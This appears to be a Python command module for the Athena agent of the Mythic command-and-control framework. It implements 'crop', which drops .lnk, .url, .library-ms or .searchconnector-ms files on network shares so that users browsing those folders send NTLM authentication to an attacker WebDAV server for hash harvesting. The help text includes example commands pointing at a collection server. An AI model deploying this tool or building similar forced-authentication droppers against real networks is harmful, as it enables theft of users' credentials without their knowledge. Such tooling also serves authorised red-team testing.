from mythic_container.MythicRPC import *
from mythic_container.MythicCommandBase import *

from .athena_utils.mythicrpc_utilities import process_artifact_response
from .athena_utils.param_utilities import load_json_arguments


class CropArguments(TaskArguments):
    def __init__(self, command_line, **kwargs):
        super().__init__(command_line, **kwargs)
        self.args = [
            CommandParameter(
                name="targetLocation",
                type=ParameterType.String,
                description="The location to drop or clean the file",
                parameter_group_info=[
                    ParameterGroupInfo(
                        required=True,
                        ui_position=0,
                        group_name="Create",
                    ),
                    ParameterGroupInfo(
                        required=True,
                        ui_position=0,
                        group_name="Clean",
                    ),
                ],
            ),
            CommandParameter(
                name="targetFilename",
                type=ParameterType.String,
                description="The filename (.lnk, .url, .library-ms, .searchconnector-ms)",
                parameter_group_info=[
                    ParameterGroupInfo(
                        required=True,
                        ui_position=1,
                        group_name="Create",
                    ),
                    ParameterGroupInfo(
                        required=True,
                        ui_position=1,
                        group_name="Clean",
                    ),
                ],
            ),
            CommandParameter(
                name="targetPath",
                type=ParameterType.String,
                description="WebDAV path location",
                parameter_group_info=[
                    ParameterGroupInfo(
                        required=True,
                        ui_position=2,
                        group_name="Create",
                    ),
                ],
            ),
            CommandParameter(
                name="targetIcon",
                type=ParameterType.String,
                description="LNK Icon location",
                default_value="",
                parameter_group_info=[
                    ParameterGroupInfo(
                        required=False,
                        ui_position=3,
                        group_name="Create",
                    ),
                ],
            ),
            CommandParameter(
                name="recurse",
                type=ParameterType.Boolean,
                default_value=False,
                description="Write the file to every sub folder of the specified path",
                parameter_group_info=[
                    ParameterGroupInfo(
                        required=False,
                        ui_position=4,
                        group_name="Create",
                    ),
                ],
            ),
            CommandParameter(
                name="clean",
                type=ParameterType.Boolean,
                default_value=True,
                description="Remove the file from every sub folder of the specified path",
                parameter_group_info=[
                    ParameterGroupInfo(
                        required=False,
                        ui_position=2,
                        group_name="Clean",
                    ),
                ],
            ),
        ]

    def _set_parameter_group(self):
        clean_param = next((a for a in self.args if a.name == "clean"), None)
        if clean_param is not None and clean_param.user_supplied:
            self.parameter_group_name = "Clean" if bool(self.get_arg("clean")) else "Create"
        elif self.parameter_group_name == "Clean":
            self.parameter_group_name = "Clean"
        else:
            self.parameter_group_name = "Create"

    async def parse_arguments(self):
        load_json_arguments(self, require_args=True, usage=CropCommand.help_cmd)
        self._set_parameter_group()

    async def parse_dictionary(self, dictionary_arguments):
        self.load_args_from_dictionary(dictionary_arguments)
        self._set_parameter_group()


class CropCommand(CommandBase):
    cmd = "crop"
    needs_admin = False
    description = "Drop or clean a file for hash collection"
    version = 1
    help_cmd = """Crop https://github.com/mdsecactivebreach/Farmer
    created by @domchell

Crop is a tool that can create LNK files that initiate a WebDAV connection when browsing to a folder where it's stored.

Supported LNK types: .lnk, .url, .library-ms, .searchconnector-ms

Drop an LNK file
crop -targetLocation \\\\myserver\\shared\\ -targetFilename Athena.lnk -targetPath \\\\MyCropServer:8080\\harvest -targetIcon \\\\MyCropServer:8080\\harvest\\my.ico

Drop a .searchconnector-ms
crop -targetLocation \\\\myserver\\shared\\ -targetFilename Athena.searchconnector-ms -targetPath \\\\MyCropServer:8080\\harvest -recurse

Clean dropped files
crop -targetLocation \\\\myserver\\shared\\ -targetFilename Athena.lnk -clean"""
    author = "@domchell, @checkymander"
    argument_class = CropArguments
    browser_script = BrowserScript(script_name="crop", author="@checkymander")
    attackmapping = ["T1187"]
    attributes = CommandAttributes(
        supported_os=[SupportedOS.Windows],
    )

    async def create_go_tasking(self, taskData: PTTaskMessageAllData) -> PTTaskCreateTaskingMessageResponse:
        group_name = taskData.args.get_parameter_group_name()
        location = taskData.args.get_arg("targetLocation")
        filename = taskData.args.get_arg("targetFilename")

        if group_name == "Clean":
            taskData.args.add_arg(
                "clean",
                True,
                type=ParameterType.Boolean,
                parameter_group_info=[ParameterGroupInfo(group_name="Clean", required=False, ui_position=2)],
            )
            display = f"clean {filename} in {location}"
        else:
            target_path = taskData.args.get_arg("targetPath")
            display = f"create {filename} in {location} -> {target_path}"

        return PTTaskCreateTaskingMessageResponse(
            TaskID=taskData.Task.ID,
            Success=True,
            DisplayParams=display,
        )

    async def process_response(self, task: PTTaskMessageAllData, response: any) -> PTTaskProcessResponseMessageResponse:
        return await process_artifact_response(task, response)
